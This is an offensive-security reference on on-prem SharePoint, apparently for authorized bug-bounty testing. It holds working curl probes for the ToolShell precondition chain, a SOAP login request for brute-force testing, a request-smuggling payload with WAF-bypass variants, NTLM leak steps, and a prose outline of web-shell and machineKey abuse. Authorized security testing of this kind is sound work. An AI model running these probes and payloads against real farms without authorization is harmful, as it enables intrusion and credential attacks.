# Microsoft SharePoint Server (on-prem) — vuln-class knowledge base

> Distilled 2026-11-09 from skills2 corpus + writeups corpus. Reference material only —
> NOT a confirmed finding. Promote any specific instance through the normal Exploitability
> Gate (AGENTS.md §10) before reporting.

## Attacker Model

On-prem SharePoint (2013/2016/2019/Subscription Edition) is one of the richest enterprise
surfaces because of three converging forces: (1) SP2013 is EoL since 2023-04-11 — every CVE
published after that date is *permanently unpatched* on SP2013 farms; SP2016/2019 reach EoL
2026-07-14. (2) CVE-2025-53770/53771 "ToolShell" — an anonymous precondition chain
(`/_layouts/15/ToolPane.aspx?DisplayMode=Edit` + anonymous `__REQUESTDIGEST` + unencrypted
ViewState) present since SP2013, never to be fixed there. (3) Custom-branded login pages forget
to disable the legacy SOAP login (`/_vti_bin/Authentication.asmx`) — the SharePoint equivalent of
WordPress XML-RPC — which accepts anonymous Forms credentials with no rate limit on most farms
even when the branded UI has lockout.

## Testing Checklist

1. Fingerprint via response headers (`SPRequestGuid`, `X-MS-InvokeApp`,
   `X-SharePointHealthScore`, `MicrosoftSharePointTeamServices`) and paths (`/_layouts/15/`,
   `/_vti_bin/`, `/_api/`, `/_catalogs/`).
2. Determine exact build via `/_vti_inf.html` (`FPVersion=`) or anonymous POST to
   `/_api/contextinfo` (`LibraryVersion`) — map to the EoL/CVE table.
3. Confirm auth mode on `/_vti_bin/Authentication.asmx` (`Mode` SOAP op → `Forms` vs `Windows`).
4. If Forms: 10-burst synthetic-username test against `Authentication.asmx` to confirm no
   rate-limit/lockout (do NOT crack a real credential — the unbounded validation itself is the
   bug).
5. ToolShell precondition probe (3 requests, see Technique Library) — sufficient evidence without
   delivering a malicious ViewState payload.
6. NTLM Type-2 challenge capture on `/_api/web/CurrentUser` for AD-topology disclosure.
7. SafeControl enumeration via `Picker.aspx` error differential.
8. Custom-branding module directory probe under `/_layouts/15/<CustomerName>/`.
9. Do NOT treat `/_layouts/15/download.aspx?SourceUrl=` as SSRF from an error-echo alone — see
   False-Positive Patterns.

## Technique / Payload Library

**Version fingerprint:**
```bash
curl -sk "https://target/_vti_inf.html"                          # FPVersion="15.00.0.000"
curl -sk -X POST "https://target/_api/contextinfo" -H "Accept: application/json;odata=verbose" \
  | jq -r '.d.GetContextWebInformation.LibraryVersion'           # full build number
```

**Legacy SOAP login bypass (`Authentication.asmx`) — critical when anonymous + no rate limit:**
```xml
POST /_vti_bin/Authentication.asmx
SOAPAction: http://schemas.microsoft.com/sharepoint/soap/Login
<soap:Envelope ...><soap:Body><Login xmlns="http://schemas.microsoft.com/sharepoint/soap/">
<username>USERNAME</username><password>PASSWORD</password></Login></soap:Body></soap:Envelope>
```
`<ErrorCode>NoError</ErrorCode>` = success + `FedAuth` cookie issued. No rate limit on most farms
even with a branded-login lockout UI in front — test with synthetic non-existent usernames only.

**ToolShell precondition chain (CVE-2025-53770 class, 3 requests, no payload delivery needed):**
```bash
curl -sk "https://target/_layouts/15/ToolPane.aspx?DisplayMode=Edit" | grep VIEWSTATEENCRYPTED
# value="" => precondition 1 met (unencrypted ViewState)
DIGEST=$(curl -sk -X POST "https://target/_api/contextinfo" -H "Accept: application/json;odata=verbose" \
  | jq -r '.d.GetContextWebInformation.FormDigestValue')          # precondition 2: anon digest mint
curl -sk -X POST -H "X-RequestDigest: $DIGEST" \
  --data "MSOSPWebPartManager_DisplayModeName=Browse&MSOTlPn_Button=none" \
  "https://target/_layouts/15/ToolPane.aspx?DisplayMode=Edit"     # precondition 3: anon state-changing POST accepted
```
Critical on EoL SP2013 (permanent). High on SP2016/2019/SE if `__VIEWSTATEENCRYPTED` is non-empty.
Real chain note: machineKey recovery is NOT a precondition for initial RCE — auth-bypass
(CVE-2025-49706, crafted Referer) + deserialization (CVE-2025-49704) give a web shell with no
machineKey knowledge; the shell then dumps machineKey for persistent/unauthenticated
re-exploitation. Don't under-assess a farm just because machineKey is unknown.

**SafeControl enumeration via Picker.aspx error differential:**
```
"Only PickerDialog types can be used with the dialog..." -> class EXISTS, not whitelisted
"Could not load type '<Class>' from assembly..."         -> class DOES NOT exist
```
Feed `Microsoft.SharePoint.*.WebControls.*` / `Microsoft.SharePoint.WebPartPages.*` type names to
enumerate reachable classes — recon for future CVE-2019-0604-family deserialization chains.

**NTLM Type-2 AD-topology leak:** anonymous Type-1 NTLM negotiate against
`/_api/web/CurrentUser` (401 but `WWW-Authenticate: NTLM`) → decode the Type-2 challenge AV-pairs
→ leaks NetBIOS domain, DNS forest, computer name. See `hunt-ntlm-info` cross-ref for full
decoder. Medium severity when paired with internet exposure + default `WIN-XXXXXXXXXXX` hostname.

**HTTP TE.CL smuggling (common on SharePoint behind AWS ELB):**
```
POST /_layouts/15/blank.htm HTTP/1.1
Content-Length: 4
Transfer-Encoding: chunked

5c
GPOST /404 HTTP/1.1
Host: x
Content-Length: 15

x=1
0
```
Expected back-end hang ~12s vs ~0.16s baseline; obfuscation variants (`Transfer-Encoding : chunked`,
mixed-case, trailing-space) bypass simple WAF rules with a similar ~6s hang.

## EoL / CVE map

| Build | Edition | Status | Notable unpatched-after-EoL CVEs |
|---|---|---|---|
| `15.0.5545.1000` | SP2013 final CU | EoL 2023-04-11 | CVE-2023-29357, CVE-2023-33160/33157/36941, CVE-2024-21318/30043/38023/38094, CVE-2025-53770/53771/29794 |
| `16.0.10416.x` | SP2016 | EoL 2026-07-14 | depends on patch level |
| `16.0.10417.x+` | SP2019 / SE | active | check monthly Patch Tuesday |

## Known False-Positive Patterns

- **`/_layouts/15/download.aspx?SourceUrl=` is NOT outbound SSRF.** It is an internal
  `SPWebApplication`/`SPFile` path resolver. External URLs return 500 "could not be found" —
  that's a failed internal resolve attempt, not a fetch. Confirmed negative in one authorized
  engagement: 38 Collaborator-tagged payloads across 12+ URL params → zero callbacks. Require an
  actual OOB hit before claiming SSRF here.
- The extension blocklist on `download.aspx` (`.ashx`, `.asmx`, `.svc`, `.config` → 500 "file
  blocked") looks like a file-existence oracle but is just policy — don't infer file presence
  from it.
- `MicrosoftSharePointTeamServices` header being stripped at the load balancer does not mean
  version is hidden — `/_layouts/15/start.aspx` body and `/_api/contextinfo`'s `LibraryVersion`
  leak it anyway.
- SP2013 EoL alone (no chained precondition) is Medium-Low compliance noise — many programs
  reject it standalone; pair with ToolShell preconditions or Authentication.asmx brute-force for
  a real severity bump.

## Evidence Requirements

- Authentication.asmx: 10-burst timing table (uniform response size/timing = no rate limit) —
  do not demonstrate a successful crack.
- ToolShell: the 3-request precondition transcript (GET ToolPane 200 + unencrypted ViewState,
  POST contextinfo 200 + valid digest, POST ToolPane w/ digest 200 no challenge).
- NTLM: the decoded AV-pair output showing AD-topology fields.
- Request smuggling: 5-trial timing comparison (hang vs. baseline) plus at least one obfuscation
  variant that also triggers the hang.

## Related Writeups

- `writeups/processed/remote-code-execution-rce-two-rce-in-sharepoint.md` (index #674,
  devanshbatham-awesome-bugbounty-writeups) — two independent RCE paths in SharePoint.

## Sources

skills2 `hunt-sharepoint/SKILL.md`; cross-refs `hunt-auth-bypass`, `hunt-ntlm-info`, `hunt-aspnet`,
`hunt-http-smuggling`, `hunt-ssrf`; writeups/index.md #674.
